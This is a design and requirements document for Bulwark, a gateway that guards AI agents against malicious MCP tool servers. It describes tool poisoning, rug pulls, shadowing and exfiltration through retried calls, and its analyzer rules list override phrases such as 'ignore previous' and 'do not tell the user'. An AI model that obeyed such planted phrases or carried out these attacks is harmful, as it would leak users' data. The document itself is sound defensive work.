| FR-042 | Gateway shall track **session taint** across all servers it serves. The configuration labels tools (and optionally prompts and resources) as `private_source`, `untrusted_source` and/or `egress_sink`. A **session** is the life of the gateway process, which serves one stdio client; taint is not reset by an upstream reconnect, a re-listing or a change notification. Any response from an item that Bulwark delivers to the client (a result, including `isError: true`, a JSON-RPC error, or an `input_required`) adds that item's source labels to the session; only a call Bulwark blocks adds nothing. Labels are never removed. **An item with no labels counts as both `untrusted_source` and `egress_sink`.** While the session holds both `private` and `untrusted`, a `tools/call`, `prompts/get` or `resources/read` of an `egress_sink` or unlabeled item is denied (`taint:trifecta`) in that server's `enforce` mode and audited in `warn`, because arguments and URIs also leave the gateway. The taint set is in the policy input (`session.taint`), so policies can be stricter. `bulwark tools list` shows each tool's labels and warns about unlabeled tools. | Should | G3 (T-06, AR-4, AR-11) |
| FR-043 | Gateway shall offer an **approval broker** for `ask` decisions. For a 2026-07-28 client that declares the `elicitation` capability with form mode in `io.modelcontextprotocol/clientCapabilities` (an empty `elicitation` object means form mode; `schema.ts` `ClientCapabilities`), Bulwark answers the call with an `InputRequiredResult` containing one form-mode `elicitation/create` input request (the tool, the server, the policy IDs and the reviewed arguments, terminal-safe) and a `requestState` that Bulwark signs (HMAC-SHA256 with a per-process key that is never stored, bound to the server, tool, argument digest, policy IDs and an expiry). The call is forwarded only when the retry carries a valid, unexpired, unused `requestState` and an `accept` answer, **and** the retry passes the full pipeline again (pin, analyzers, taint, secrets, policy), where the token only turns the signed `ask` into `allow`. **Bulwark consumes its own round-trip:** the retry is matched to Bulwark's prompt, not to an upstream `input_required` (FR-035 does not apply to it), and the call forwarded upstream is the original call, without Bulwark's `requestState` or `inputResponses`. If the upstream then answers that call with its own `input_required`, FR-035 handles it as usual, and the client's retry, matched to it, is covered by the same approval only if its `arguments` have the digest the approval signed; a retry with changed arguments is prompted again (or denied, for a client that can't elicit). Otherwise `ask` is deny, as in v0.1. Each prompt, answer, expiry and forged state is audited. | Should | G3 (T-12, T-24) |
| FR-047 | Gateway shall support **external audit anchors**. `bulwark audit checkpoint` prints the head hash and record count of each audit stream for the operator to store outside the state directory. `bulwark audit verify --anchor FILE` fails if a stream is shorter than the anchor or if its record at the anchor's position doesn't have the anchor's hash, which detects truncation and wholesale rewrites from before the anchor. | Should | G4 (T-09, AR-6) |
| FR-048 | Gateway shall **pin and block prompts and resource templates** as it does tools: each definition from `prompts/list` and `resources/templates/list` is fingerprinted, and in `enforce` a new, changed or high-finding definition is removed from listings and `prompts/get` or a matching `resources/read` is refused until it is approved with `bulwark tools approve --prompt` or `--resource-template`. | Should | G2 (AR-8) |

**Later (v0.3+)**
| ID | Requirement | Priority |
|---|---|---|
| FR-044 | Prompt-injection classifier tier (CPU-only, runs in CI) | Later |
| FR-045 | OpenTelemetry and OCSF audit export | Later |
| FR-046 | Optional live-model mode: run scenarios with a real agent against a user-supplied OpenAI-compatible endpoint | Later |

### 2.2 Non-functional requirements
| ID | Category | Requirement | Measure |
|---|---|---|---|
| NFR-001 | Cost | Development, CI, and demo use no paid service | Dependency and workflow review |
| NFR-002 | Automation | All verification runs in GitHub Actions. No requirement needs a manual or local test step by the maintainer. | Every NFR and FR maps to a CI job (§10) |
| NFR-003 | Lab safety | The suite passes in a container with all networking disabled except loopback. Any other connection attempt fails the run. | CI job runs the suite under `strace -f -e trace=connect` (or an equivalent syscall trace, fixed in spec 001); any `connect` to a non-loopback, non-Unix address fails the job |
| NFR-004 | Performance | Gateway pipeline adds p95 < 5 ms per message (no ML, no human approval), measured **in-process** with the upstream excluded | Go benchmark over a fixed corpus of recorded messages with a fixed iteration count; gates at 5 ms (far above the expected cost, so shared-runner noise cannot flip it). End-to-end latency, including upstream and verify-before-call round trips, is reported in the job summary but not gated |
| NFR-005 | Reliability | Gateway fails closed by default if policy evaluation errors | Fault-injection test |
| NFR-006 | Integrity | `audit verify` detects any modified, inserted, or deleted audit record | Tamper tests |
| NFR-007 | Privacy | No data leaves the host: no telemetry, no external calls by the gateway. *v0.2:* the only outbound connections are to the upstream URLs in the configuration (FR-040) | Network test in CI; the HTTP suite runs against loopback upstreams only |
| NFR-008 | Determinism | Suite results are identical across reruns (no flaky tests) | Each CI run executes the suite twice and compares results |
| NFR-009 | CI time | The full CI pipeline finishes in ≤ 10 minutes | CI timing |
| NFR-010 | Portability | Linux and macOS supported; Windows best-effort | Linux and macOS on every PR, in parallel (C-4) |
| NFR-011 | Usability | A reviewer goes from clone (or release download) to demo output in ≤ 10 minutes | Documented quickstart, scripted in CI |
| NFR-012 | Supply chain | Releases are built in CI with an SBOM and signatures (Sigstore) | Release workflow |
| NFR-013 | Resource limits | Configurable maximum message size (default 4 MiB), JSON nesting depth (default 64), outstanding requests, and notification rate. Exceeding a limit produces an error and an audit record, not a crash | Fuzz and limit tests in CI |
| NFR-014 | Attack surface | v0.1 Gateway opens no network listeners and makes no network connections; policies cannot either (T-19). *v0.2:* still no listeners; outbound connections only to configured upstream URLs, from one package (ADR-0005) | Network-disabled, syscall-traced CI run (as in NFR-003); a CI check that fails if Bulwark's own packages import `net` or `net/http` directly, **except `internal/upstream/httpup`** (dependencies such as OPA may link them, which is why the trace is the real check); a test that loading a policy using `http.send` fails; in v0.2, the CI trace also fails on any `bind`/`listen` by `bulwark` and on any `connect` to an address that is not a configured upstream. CI configures upstreams by IP-literal loopback addresses, so the trace needs no DNS; outside CI, resolving a configured hostname is the only other connection allowed |
| NFR-015 | Dependency hygiene | Dependencies pinned (`go.sum`); `govulncheck`, GitHub dependency review, and a repository secret scan run in CI; no known-vulnerable dependency at release | CI job (§10.2) |

### 2.3 Constraints and assumptions
| ID | Type | Statement |
|---|---|---|
| C-1 | Constraint | $0 budget (NFR-001). No paid APIs, hosted services, or paid GitHub features. |
| C-2 | Constraint | Maintainer time is 1–2 hours/week. Claude designs, builds, and tests; the maintainer reviews PRs (≤ 30 minutes each). |
| C-3 | Constraint | No manual testing or local model runs (NFR-002). |
| C-4 | Constraint | The repo is **public** (since 2026-11-26). Standard GitHub-hosted runners are free for public repositories, Linux and macOS alike, so CI has no minute budget. The remaining limit is wall time (NFR-009). *(Before v0.10 the repo was private, with a 2,000-minute monthly allowance; decision 21 is amended accordingly.)* |
| A-1 | Assumption | Protocol-level replay is a faithful test of Bulwark's controls, because Bulwark acts only on protocol messages. It does **not** show how often a model would follow the malicious instructions. The docs cite published research for that (R3 in IDEA.md). |
| A-2 | Assumption | The official Go MCP SDK (stable since v1.0.0; v1.7.0 supports revision 2026-07-28) is sufficient for the **lab servers**. The replay client sends raw scripted JSON-RPC (§5.9, decision 29), and the gateway parses JSON-RPC itself (ADR-0003). |

---

## 3. Users and use cases ✅

### 3.1 Personas
See [IDEA.md](IDEA.md#target-users). The primary persona for v0.1 is the **developer using agents**. The **portfolio reviewer** is a first-class persona: the README, demo, and design docs are written for a 10-minute evaluation.

### 3.2 Use cases
| ID | Actor | Trigger | Main flow | Outcome | Traces to |
|---|---|---|---|---|---|
| UC-01 | Portfolio reviewer | Opens the repo | Reads the README, runs `make demo` (or the container) | Sees each attack succeed without Bulwark and get blocked with it, in one table | FR-007, NFR-011 |
| UC-02 | Developer | Adds a third-party stdio server | Wraps it with `bulwark wrap -- <cmd>` in `learn` mode, reviews findings, switches to `enforce` | Poisoned description flagged; tool hidden until approved | FR-020…022, FR-027 |
| UC-03 | Developer | A server silently changes a tool (rug pull) | Gateway detects a fingerprint mismatch on the next `tools/list` | Tool quarantined; `bulwark tools diff` shows the change | FR-021, FR-027 |
| UC-04 | Developer | A hijacked agent tries to send data to an unapproved domain | Policy with a domain allowlist evaluates the `tools/call` | Call denied with the policy ID; audit record written | FR-023, FR-024, FR-026 |
| UC-05 | IR analyst | Investigating an agent's actions | `bulwark audit verify`, then `audit tail` filtered by session | Integrity confirmed; session reconstructed | FR-026, FR-027 |
| UC-06 | Contributor | Wants to add an attack | Proposes a scenario through the issue template; implements it under `lab/` with a manifest | CI runs it on every PR from then on | FR-001…005 |

### 3.3 Hero demos (README and launch write-up)
1. **UC-01 "Attacks vs. Bulwark"**: one table and a terminal recording of six attacks, each succeeding directly and blocked through Bulwark.
2. **UC-03 "Rug pull caught"**: a tool changes after approval, is quarantined, and the diff is shown.

---

## 4. Architecture ✅

v0.1 architecture: one Bulwark process per wrapped stdio server, written in Go ([ADR-0003](docs/adr/0003-implementation-language.md)), with policies in OPA/Rego ([ADR-0004](docs/adr/0004-policy-engine.md)). It opens **no network listeners** and makes **no network connections** (NFR-014).

### 4.1 System context

```mermaid
flowchart LR
  subgraph Host["Agent host (TB1)"]
    C["MCP client<br/>(IDE, desktop app, agent)"]
  end
  subgraph BW["bulwark wrap -- &lt;cmd&gt; (TB2)"]
    FE["Client side<br/>stdin / stdout"]
    PL["Message pipeline<br/>parse → intercept → re-serialize"]
    BE["Upstream side<br/>child process pipes"]
  end
  subgraph Up["Upstream MCP server (untrusted, TB3)"]
    S["child process<br/>(optionally inside a container)"]
  end
  subgraph St["Local state (TB4)"]
    CF["config.yaml"]
    PN["pins.json"]
    PO["policies/*.rego"]
    AU["audit.jsonl"]
  end
  OP(["Operator"])
  C <-->|"JSON-RPC over stdio"| FE
  FE <--> PL <--> BE
  BE <-->|"stdin/stdout<br/>(stderr passed through)"| S
  PL --- CF
  PL --- PN
  PL --- PO
  PL --> AU
  OP -->|"bulwark tools / audit / policy<br/>(separate CLI invocations)"| St
```

The MCP client launches `bulwark wrap -- <server command>` instead of the server. Bulwark starts the real server as a child process and sits on both pipes. To the client it is a server, and to the server it is a client.

### 4.2 Components

**Gateway (`bulwark`)**
| Package | Responsibility | Key requirements |
|---|---|---|
| `cmd/bulwark` | CLI entry point: `wrap`, `tools`, `policy`, `audit` | FR-027 |
| `internal/jsonrpc` | Strict framing and parsing of newline-delimited JSON-RPC: size limits, duplicate-key rejection, UTF-8 validation, canonical re-serialization | FR-028, NFR-013 |
| `internal/mcprev` | Protocol revision handling: detects each message's revision (per-request `_meta` for 2026-07-28, negotiated version for 2025-11-25), maps revision-specific shapes (handshake vs. `server/discover`, MRTR vs. server-initiated requests, change-notification forms) onto one internal model for the interceptors | FR-036 |
| `internal/proxy` | Owns both pipes and the child process lifecycle. Tracks request IDs per direction, routes messages through the pipeline, issues gateway-originated requests in a reserved ID space | FR-020, FR-030, FR-031 |
| `internal/pipeline` | Ordered interceptors keyed by (direction, method). Each returns *forward*, *modify*, or *block with error* | FR-020…025 |
| `internal/registry` | JCS canonicalization, whole-object fingerprints for tools and server metadata, pin store (JSON file), `learn`/`warn`/`enforce` modes, diffs | FR-021, FR-030, FR-033 |
| `internal/analyzers` | Analyzer interface, text normalization helpers, the first four analyzers, applied to every model-visible channel in §4.5 | FR-022, FR-033, FR-034 |
| `internal/policy` | Embedded OPA: decision-input builder (including derived attributes such as cleaned paths and URL hosts), prepared queries, decision combining | FR-023, FR-024, NFR-005 |
| `internal/redact` | Secret detectors (patterns in v0.1; entropy later) for arguments, MRTR input responses, and results | FR-025, FR-035 |
| `internal/audit` | Hash-chained JSONL writer, `verify`, `tail` | FR-026, NFR-006 |
| `internal/config` | YAML configuration with JSON Schema validation | — |
| `internal/upstream/httpup` (v0.2) | Streamable HTTP, presented to the proxy as a child process's stdin and stdout; the only package allowed to import `net/http` (ADR-0005) | FR-040 |
| `internal/aggregate` (v0.2) | The `serve` router: namespaces, ID mapping, merged listings, discovery, listen fan-out, failure isolation (§5.11) | FR-041 |
| `internal/taint` (v0.2) | Session taint set and the `taint:trifecta` check (§5.12) | FR-042 |
| `internal/broker` (v0.2) | Approval prompts and signed `requestState` (§5.13) | FR-043 |
| `internal/termsafe` | Neutralizes untrusted text before printing it to a terminal: every code point in Unicode categories Cc, Cf, Zl, and Zp is shown as `\u{XXXX}` (controls, ANSI escapes, bidi and zero-width characters, Tag-block characters) | FR-029 |

**Attack suite (`lab/`)**
| Package | Responsibility | Key requirements |
|---|---|---|
| `lab/cmd/bulwark-lab` | One binary containing lab servers L-01…L-08 (built on the official Go SDK). Refuses to start unless `BULWARK_LAB=1`; prints a `LAB ONLY` banner to stderr | FR-001, FR-002, FR-008 |
| `lab/scenarios/*.yaml` | Scenario manifests: technique, mappings, replay script, expected observables per condition | FR-001, FR-004 |
| `lab/replay` | Replay client: a scripted raw JSON-RPC driver (not the SDK, decision 29) that executes a replay script under a chosen protocol revision and records the transcript | FR-003 |
| `lab/suite` | Go tests: for each scenario × condition × revision, start the stack, replay, read the observation log, assert. All scenarios run under 2026-07-28; a compatibility subset (L-01, L-02, L-07) also runs under 2025-11-25 | FR-004, FR-036, NFR-008 |
| `tools/ci-summary` | Renders suite results (JSON) as a Markdown table for the GitHub Actions job summary and the README | FR-005 |

**Sink design:** lab servers never use the network. Their "exfiltration" tools append to an **observation log** file given by `BULWARK_LAB_OBS`, which the suite reads to compute observables. This is safer than a loopback listener and lets the suite run with networking fully disabled (NFR-003).

### 4.3 Repository layout (v0.1)
```
cmd/bulwark/            CLI
internal/               gateway packages (§4.2)
lab/                    LAB ONLY: attack servers, scenarios, replay client, suite
  cmd/bulwark-lab/
  scenarios/
  replay/
  suite/
testdata/corpora/       detection corpora (MCPTox subset, benign definitions)
policies/examples/      example Rego policies + their tests
tools/ci-summary/
docs/                   ADRs, workflow, write-ups
.github/workflows/      CI: test, suite, lint, vuln scan, release
```

### 4.4 Key flows

**Server metadata (`server/discover` under 2026-07-28, `initialize` under 2025-11-25)**
```mermaid
sequenceDiagram
  participant C as Client
  participant B as Bulwark
  participant U as Upstream
  C->>B: server/discover (2026-07-28) or initialize (2025-11-25)
  B->>U: forwarded (re-serialized)
  U-->>B: supportedVersions / protocolVersion, capabilities, instructions, server info
  B->>B: record revision(s), fingerprint metadata (JCS), compare with pin
  B->>B: run analyzers on instructions and descriptive fields
  B->>B: enforce + unapproved, changed, or high finding → remove instructions and free-text fields
  B->>B: audit(metadata, findings, pin status)
  B-->>C: re-serialized, possibly reduced result
```
Under 2026-07-28 a client may never call `server/discover`. Bulwark then issues its own `server/discover` (reserved ID namespace, FR-031) on the first client request, so server metadata is always pinned and audited even if it never reaches the client. This covers every route: in the 2026-07-28 schema, `instructions` appears only in `DiscoverResult`.

**Tool discovery (`tools/list`)**
```mermaid
sequenceDiagram
  participant C as Client
  participant B as Bulwark
  participant U as Upstream
  C->>B: tools/list (id 7)
  B->>U: tools/list (id 7)
  U-->>B: result: tool definitions (+ nextCursor)
  B->>B: strict parse, canonicalize (JCS), fingerprint
  B->>B: compare with pins: new / unchanged / changed
  B->>B: run analyzers, record findings
  B->>B: apply mode: learn / warn / enforce (hide unapproved tools)
  B->>B: audit(discovery, findings, pin status)
  B-->>C: re-serialized, filtered result (id 7)
```
Paginated results (`nextCursor`) are handled page by page. A tool-change notification from upstream (`notifications/tools/list_changed` in both revisions; under 2026-07-28 it arrives only on a client-opened `subscriptions/listen` stream and carries `io.modelcontextprotocol/subscriptionId`) is forwarded to the client and invalidates the gateway's cached view, so the next `tools/list` is re-checked. `ttlMs` and `cacheScope` hints are recorded in the audit log and feed the re-check schedule (§5.3).

**Tool invocation (`tools/call`)**
```mermaid
sequenceDiagram
  participant C as Client
  participant B as Bulwark
  participant U as Upstream
  C->>B: tools/call {name, arguments} (id 9)
  opt enforce mode and pin check is stale
    B->>U: tools/list (id "bulwark-1", gateway-originated)
    U-->>B: definitions (consumed, not forwarded)
    B->>B: re-verify fingerprint of the called tool
  end
  B->>B: tool approved? (else deny)
  B->>B: secret scan on arguments → redact / finding
  B->>B: policy(tool, arguments, derived attributes, findings)
  alt deny
    B-->>C: error result with policy ID (id 9)
  else allow
    B->>U: tools/call, re-serialized, possibly redacted (id 9)
    U-->>B: result
    alt resultType "input_required" (MRTR, 2026-07-28)
      B->>B: analyze input requests (FR-034), audit
      B-->>C: input_required result (id 9)
      Note over C,B: client retries as a NEW tools/call<br/>(new id, inputResponses + requestState):<br/>full pipeline again, inputResponses<br/>secret-scanned and in the policy input (FR-035)
    else complete
      B->>B: secret scan on content, structuredContent → redact
      B-->>C: result (id 9)
    end
  end
  B->>B: audit(call, revision, decision, policy IDs, latency)
```
**MRTR retries (FR-035):** under 2026-07-28, a server asks for more input by returning `input_required` instead of sending its own request. The client's answers travel back to the server inside the retried `tools/call`, which makes them an exfiltration channel. Bulwark therefore gives the retry no shortcut: it is pin-checked, secret-scanned, and evaluated by policy like any other call, with `input.request.input_responses` and `input.request.is_retry` available to policies (§5.3). Under 2025-11-25 the same requests arrive as server-initiated `sampling/createMessage`, `elicitation/create`, or `roots/list`; v0.1 passes those through and audits them (decision 6).
**Verify before call (FR-030), and what it does and does not buy:** a changed definition can only reach the model through a `tools/list` response, and Bulwark already checks every one of those (FR-021). So the poisoning half of a rug pull is caught without any re-check. The re-check adds one thing: it notices that the server's **implementation has changed** (a new definition) even when the client never re-lists, and blocks calls to the changed tool until it is re-approved. That is a useful signal of a behavioral change, but only a signal. A malicious server defeats it by always answering `tools/list` with the pinned definition, which is exactly the behavioral rug pull in T-06 (AR-4). The re-check therefore runs when Bulwark's view is stale (after a change notification, when `ttlMs` expires, or after `pin_recheck_max_age`, default 300 s), not before every call. Re-checking before every call is opt-in, because it doubles upstream traffic and can disturb stateful servers for little extra protection.

**Attack suite run (CI)**
```mermaid
sequenceDiagram
  participant T as Suite test
  participant R as Replay client
  participant B as Bulwark (or none)
  participant L as bulwark-lab Lxx
  participant O as Observation log
  T->>T: fresh temp dir, BULWARK_LAB=1, BULWARK_LAB_OBS=path
  T->>R: start with condition (none / bulwark-warn / bulwark-enforce) and revision
  R->>B: replay script (server/discover or initialize, tools/list, tools/call, MRTR retries…)
  B->>L: (forwarded or blocked)
  L->>O: record calls and "exfiltrated" canaries
  R-->>T: transcript (messages received)
  T->>O: read observations
  T->>T: compute observables, assert expectations, emit results JSON
```

**Decided in this draft** (§14.1): one process per server (no aggregation in v0.1), file-based sink, verify-before-call by default, two supported revisions without translation, MRTR retries as full calls. Deny formats are decided in §6.6: a hidden tool gets a protocol error, a policy deny gets a tool result with `isError: true`.

### 4.5 Model-visible channels
Every place where server-supplied text can reach the model or the user, and what v0.1 does about it. This table bounds the claim in §1.1: a channel not marked **pinned** or **blocked** is a residual risk (§7.6).

| # | Channel | Revision | Reaches | v0.1 handling | Requirement | Residual |
|---|---|---|---|---|---|---|
| CH-1 | Tool definitions (whole object) | both | Model | **Pinned, analyzed, hidden** in `enforce` until approved | FR-021, FR-022, FR-030 | AR-5 |
| CH-2 | Server `instructions` and server info | both (`server/discover` or `initialize`) | Model (clients may add instructions to the model's context) | **Pinned, analyzed, stripped** in `enforce` until approved | FR-033 | AR-5 |
| CH-3 | Tool results: `content`, `structuredContent` | both | Model | Secrets redacted; injection **not** detected in v0.1 | FR-025 | AR-7, AR-9 |
| CH-4 | Prompts: `prompts/list` metadata, `prompts/get` messages | both | Model (when the user picks a prompt) | Analyzed and audited; not pinned or blocked | FR-034 | AR-8 |
| CH-5 | Resources: list and template metadata, `resources/read` contents | both | Model | Metadata analyzed; contents secret-scanned; audited | FR-025, FR-034 | AR-8, AR-9 |
| CH-6 | MRTR input requests (elicitation text, sampling prompts) | 2026-07-28 | User and model | Analyzed and audited; the answers are policy-checked on retry | FR-034, FR-035 | AR-8 |
| CH-7 | Server-initiated sampling, elicitation, roots | 2025-11-25 | User and model | Passed through and audited | FR-026 | T-05 |
| CH-8 | Upstream error messages and `data` | both | Model (often shown as tool output) | Secret-scanned and audited | FR-025 | AR-9 |
| CH-9 | Logging and progress notifications | both (logging deprecated in 2026-07-28) | Usually user only; treated as possibly model-visible, because client behavior varies | Rate-limited and audited | NFR-013 | AR-9 |

## 5. Detailed design ✅

Scope: v0.1 only. Later features (taint, approval broker, classifier) keep short placeholders in §5.10 so their interfaces are not designed twice.

### 5.1 Message pipeline
Implemented by `internal/jsonrpc` (framing, strict parsing, lossless re-serialization), `internal/mcprev` (§5.2), `internal/pipeline` (the interceptor chain), and `internal/proxy` (pipes, request tracking, upstream lifecycle). Every message, in either direction, passes the same stages. A failure at any stage produces the error response in §6.6 and an audit record. It never produces a silent pass-through (NFR-005, T-15).

```mermaid
flowchart LR
  R["read line<br/>(≤ max_message_bytes)"] --> P["strict parse<br/>(FR-028)"]
  P --> K["classify<br/>request / response / notification,<br/>direction, method"]
  K --> V["revision detect<br/>(§5.2, FR-036)"]
  V --> I["interceptor chain<br/>for (direction, method)"]
  I --> S["re-serialize<br/>(lossless)"]
  S --> W["write line"]
  I --> A[("audit")]
```

**Concurrency:** two reader goroutines (client→server, server→client) and one writer per pipe, guarded by a mutex so that gateway-originated messages and forwarded messages never interleave within a line. The outstanding-request table is bounded (`max_outstanding_requests`, NFR-013). An interceptor panic is recovered and becomes a block decision.

**Interceptor contract (Go, illustrative):**
```go
type Verdict int // Forward, Modify, Block

type Interceptor interface {
	Name() string                    // appears in audit records as the control ID
	Match(m *Message) bool           // direction + method (+ revision) filter
	Handle(ctx context.Context, m *Message, s *Session) (Verdict, *Message, []Finding, error)
}
```

**Interceptor order (v0.1):**
| Direction | Method / message | Interceptors, in order | Requirements |
|---|---|---|---|
| client → server | any request | revision check → request-ID tracking → limits | FR-031, FR-036, NFR-013 |
| client → server | `tools/call` | MRTR checks (§5.7) → pin check (verify-before-call when stale) → secret scan of `arguments` and `inputResponses` (deny per config) → policy | FR-021, FR-025, FR-030, FR-035, FR-023, FR-024 |
| client → server | `prompts/get`, `resources/read` retries | MRTR checks (§5.7) → secret scan of `inputResponses` | FR-025, FR-035 |
| server → client | `server/discover` / `initialize` result | metadata fingerprint and pin → analyzers → strip in `enforce` | FR-033 |
| server → client | `tools/list` result | fingerprint and pin → analyzers → mode filter (hide) | FR-021, FR-022 |
| server → client | `tools/call` result | `input_required` handling (analyzers on `inputRequests`, record correlation) **or** secret scan of `content`, `structuredContent` | FR-025, FR-034, FR-035 |
| server → client | `prompts/*`, `resources/*` results | analyzers on metadata and prompt messages; secret scan of text contents; audit only | FR-025, FR-034 |
| server → client | error responses | secret scan of `message` and `data` | FR-025 |
| server → client | notifications | rate limit; `notifications/tools/list_changed` marks the tool view stale | FR-030, NFR-013 |
| server → client | **request** (2025-11-25 only) | analyzers on text, audit, forward | T-05, decision 6 |
| server → client | **request** under 2026-07-28 | protocol violation: block (`enforce`) or audit (`learn`, `warn`) | FR-036 |

**Gateway-originated requests** (its own `server/discover` and re-check `tools/list`) use string IDs `bulwark-<random 128-bit hex>-<counter>`. The random prefix is chosen per process, so a client cannot predict or collide with it (FR-031, T-04). Their responses are consumed and never forwarded.

**Upstream process lifecycle:**
- Started with `exec` directly (never through a shell), the client's environment passed through unchanged, and stderr passed through byte-for-byte.
- If the client closes stdin, Bulwark closes the upstream's stdin, waits 5 s, then sends SIGTERM, then SIGKILL after another 5 s.
- If the upstream exits, Bulwark flushes the audit log and exits with the upstream's exit code. Exit code 70 means Bulwark itself failed.

### 5.2 Protocol revision handling (`internal/mcprev`)
| Situation | Revision assigned | Notes |
|---|---|---|
| Request carries `_meta["io.modelcontextprotocol/protocolVersion"]` | That value | 2026-07-28 rule; checked against the supported set |
| `initialize` request | `params.protocolVersion`; the connection is marked **legacy-negotiated** with the version in the result | 2025-11-25 rule |
| Request without the `_meta` key on a legacy-negotiated connection | The negotiated version | |
| Request without the key on a connection never negotiated | **unknown** | `enforce`: rejected with `UnsupportedProtocolVersionError` (-32022) listing the supported revisions; `learn`/`warn`: forwarded with a `revision.unknown` finding |
| Supported revisions | `2026-07-28`, `2025-11-25` | Anything else is unsupported (FR-036) |
| A modern request on a legacy-negotiated connection, or the reverse | Per message, as above, plus a `revision.mixed` finding | T-17 |

Both revisions are mapped onto one internal model, so every interceptor is written once:
| Internal event | 2026-07-28 source | 2025-11-25 source |
|---|---|---|
| `ServerMetadata{instructions, serverInfo, capabilities}` | `server/discover` result; `serverInfo` from result `_meta` | `initialize` result |
| `ToolViewStale` | `notifications/tools/list_changed` on a `subscriptions/listen` stream | `notifications/tools/list_changed` |
| `InputRequired{inputRequests, requestState}` | `tools/call` result with `resultType: "input_required"` | — |
| `ServerRequest{method, params}` | — (violation) | `sampling/createMessage`, `elicitation/create`, `roots/list` |

**Bulwark's own `server/discover`:** under 2026-07-28, if the client's first modern request is not `server/discover`, Bulwark sends its own first (reserved ID) and pins and analyzes the result **before** forwarding the client's request. This adds one round trip, once per process, and means server metadata is always checked before any tool use.

### 5.3 Server identity, fingerprints, and the pin store (`internal/registry`)
**Server identity** comes only from Bulwark's side, never from the server (its `serverInfo` is self-reported and untrusted):
- `server_id`: the name the operator gives with `--server-id`. It is required in `enforce` mode. In `learn` and `warn` modes the default is `auto-<first 12 hex digits of command_digest>`, printed at startup, so pins and audit files are still keyed consistently.
- `command_digest`: SHA-256 over the canonical form of `{argv, resolved executable path, SHA-256 of the executable file}`.

This identifies *what was asked to launch*, not every file the server loads. A command like `npx -y some-package` fetches whatever version is current, so `bulwark wrap` warns (`identity.unpinned_package`) when an `npx`/`uvx` argument has no exact version, or a `docker run` image has no `@sha256:` digest. A changed `command_digest` is treated as a changed server: in `enforce` mode all of its tools and metadata are hidden or stripped until re-approved with `bulwark tools approve`.

**Fingerprints** are `sha256:` over a canonical JSON form of the object, minus an explicit exclude list that is empty by default. The canonical form follows RFC 8785 (JCS) for key ordering and string escaping. It deliberately **deviates for numbers**: it keeps the exact decimal literal instead of JCS's IEEE-754 form. Strict JCS would map two different large integers to the same double, letting a server change a number without changing the fingerprint, and would conflict with lossless forwarding (FR-028). The deviation is documented and tested.

**Pin store:** one JSON file per server, `<state_dir>/pins/<server_id>.json`. Writes are atomic (temp file + rename) under an advisory file lock, because several Bulwark processes may wrap the same server (one per client window). Format in §6.4.

**Modes:**
| Mode | New or changed tool | Changed or unapproved metadata | High-severity finding |
|---|---|---|---|
| `learn` | Pinned automatically; audited. A **rejected** pin is never changed by `learn` | Pinned automatically; audited | Audited |
| `warn` | Forwarded; `pin.unapproved` / `pin.changed` finding | Forwarded; finding | Forwarded; finding |
| `enforce` | **Hidden** from `tools/list`; calls get "Unknown tool" | `instructions` and free-text fields **stripped** | Tool **hidden** / metadata **stripped** until approved |

**Re-check schedule (FR-030; details in spec 003):**
- **Normalizing `ttlMs`:** values that are missing, zero or negative, non-integer, non-finite, or above 2^31 count as no hint, so a server can't switch off age-based re-checks with a bad value.
- **When the view is stale:** after an **event**, meaning a `ToolViewStale` notification or a pin-store change on disk (for example after a CLI approval); or **by age**, when its age exceeds `max(min(ttlMs, pin_recheck_max_age), pin_recheck_min_age)`, which is never earlier than an age re-check is allowed.
- **Rate limits:** event-triggered re-checks run at most once per second; age-triggered ones at most once per `pin_recheck_min_age` (default 30 s, and must not exceed `pin_recheck_max_age`). In `enforce` mode, a call that arrives while the view is stale and a re-check isn't yet allowed is **blocked** (`pin.recheck_pending`). That can happen only within a second of an event, so honest servers aren't blocked, and a notification flood can only hurt the server's own availability.
- **Gateway-originated requests** carry the triggering client request's `_meta`, time out after `limits.gateway_request_timeout` (10 s), and follow `nextCursor` for at most 100 pages or 16 MiB, failing closed beyond that.

**Diffs** (`bulwark tools diff`) show a path-based structural diff of the JSON plus a line diff for long strings. All untrusted text goes through `termsafe` (FR-029).

### 5.4 Analyzers (`internal/analyzers`)
Each analyzer receives the text fields of one channel (§4.5) as `(json_pointer, string)` pairs and returns findings:

```json
{"analyzer": "text.imperative", "rule": "ignore-previous", "severity": "high",
 "channel": "CH-1", "location": "/tools/3/description", "excerpt": "…<IMPORTANT> ignore previous…"}
```
Excerpts are at most 120 characters, secret-redacted, and stored as escaped text.

**v0.1 analyzers** (FR-022 minimum set):
| Analyzer | Detects | Default severity | Method |
|---|---|---|---|
| `unicode.hidden` | Unicode Tags block (U+E0000–U+E007F), zero-width characters, bidi controls, and other format/control characters in names and descriptions | high (Tags, bidi); medium (zero-width) | Code-point classes; no heuristics |
| `text.imperative` | Model-directed instructions: "ignore previous", "do not tell the user", `<IMPORTANT>`-style blocks, role-play preambles, "before using this tool, read …" | high / medium per rule | Rule file of RE2 patterns over raw **and** normalized text (NFKC, case fold, zero-width removed) |
| `text.cross_reference` | Text in one tool's definition that names another tool of the same server, or tells the agent how to call it (shadowing) | high when combined with an imperative; low alone | Compares against the current tool names in the registry |
| `schema.side_channel` | Free-text parameters unrelated to the stated purpose that solicit context (`context`, `notes`, `metadata`, `debug_info`), especially with descriptions asking for "conversation", "previous messages", keys, or file contents | high / medium | Parameter-name and description rules |

The rules are data: a versioned YAML file embedded in the binary (`go:embed`), using Go's RE2 engine (linear time, no ReDoS). The seed notes' `text.sensitive_ref`, `annotation.mismatch`, and `size.anomaly` analyzers move to v0.2.

**Detection corpora (FR-006):**
- **Poisoned:** all 485 poisoned tool descriptions in MCPTox's `pure_tool.json` (github.com/zhiqiangwang4/MCPTox-Benchmark, CC BY 4.0, AAAI 2026), with attribution in a NOTICE file. Neither corpus is committed: CI downloads the pinned files and checks their SHA-256 (decision 43).
- **Benign:** the clean, authentic tool definitions of the same real-world servers, from MCPTox's `response_all.json`. These texts come from third-party servers, which MCPTox's license doesn't cover, so only the 42 servers with a permissive upstream license file are kept (322 tools; per-server license and URL recorded). This is larger and better matched than the official reference-servers repository, which now has only 7 servers (spec 004).

Both corpora are split **by server** (`sha256(server)[0] & 1`): whole servers go into a **tuning** half (used while writing rules) or a **held-out** half. CI reports detection and false-positive rates per analyzer **on the held-out half**, with Wilson 95 % intervals, so the rules can't simply be fitted to the test data.

### 5.5 Secret detection and redaction (`internal/redact`)
